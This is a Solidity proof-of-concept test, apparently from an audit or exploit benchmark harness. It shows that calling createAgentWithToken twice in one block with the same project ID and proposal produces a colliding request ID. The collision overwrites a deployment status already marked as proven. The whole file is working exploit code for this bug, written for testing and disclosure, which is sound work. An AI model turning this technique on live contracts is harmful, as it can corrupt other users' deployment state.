// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L12_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);
    uint256 internal constant COST = 100e18;

    bytes32 internal constant PID = keccak256("project-id");
    string internal constant BASE64_PROPOSAL = "proposal";
    string internal constant SERVER_1 = "https://one.example";
    string internal constant SERVER_2 = "https://two.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_admin_action", 1);

        _victim(USER);
        _attacker(USER);
        _protocol(address(blueprint));

        _setupPayment();

        bytes32 requestId = _createFirstRequest();
        _submitProof(requestId);

        // Same projectId and base64Proposal, different serverURL, same block.
        vm.prank(USER);
        bytes32 secondRequestId =
            blueprint.createAgentWithToken(PID, BASE64_PROPOSAL, WORKER, SERVER_2, address(mockToken));

        // If the second call succeeds, it collides with the first requestID and
        // overwrites the deployment status that was already set to GeneratedProof.
        assertEq(secondRequestId, requestId, "requestID did not collide");
    }

    function _setupPayment() private {
        mockToken.mint(USER, COST * 2);

        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createFirstRequest() private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(PID, BASE64_PROPOSAL, WORKER, SERVER_1, address(mockToken));
    }

    function _submitProof(bytes32 requestId) private {
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PID, requestId, "proof");
    }
}
